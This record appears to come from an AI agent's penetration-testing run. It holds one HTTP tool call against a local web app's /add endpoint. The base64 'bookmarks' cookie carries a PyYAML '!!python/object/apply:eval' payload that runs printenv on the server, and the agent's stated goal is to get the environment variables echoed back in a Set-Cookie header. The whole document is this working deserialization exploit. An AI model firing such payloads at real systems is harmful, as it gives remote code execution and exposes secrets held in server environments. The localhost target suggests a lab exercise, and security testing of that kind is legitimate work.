# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success if 302 Set-Cookie contains yaml.dump of env string from eval popen","directly_call_identifier":"post_add_eval_exfil_noredirect","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"\u003c|TOOL_PARAM_headers_jUwe|\u003e\nCookie: bookmarks=LSAhIXB5dGhvbi9vYmplY3QvYXBwbHk6ZXZhbCBbIl9faW1wb3J0X18oJ29zJykucG9wZW4oJ3ByaW50ZW52JykucmVhZCgpIl0K; user=96ad785063674bd9a4ad7ec5febdc48e\nContent-Type: application/x-www-form-urlencoded\n\u003c|TOOL_PARAM_headers_END_jUwe|\u003e","https":"auto","method":"POST","post-params":"name=normaltest\u0026url=http://example.com","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32862/add"}}
```

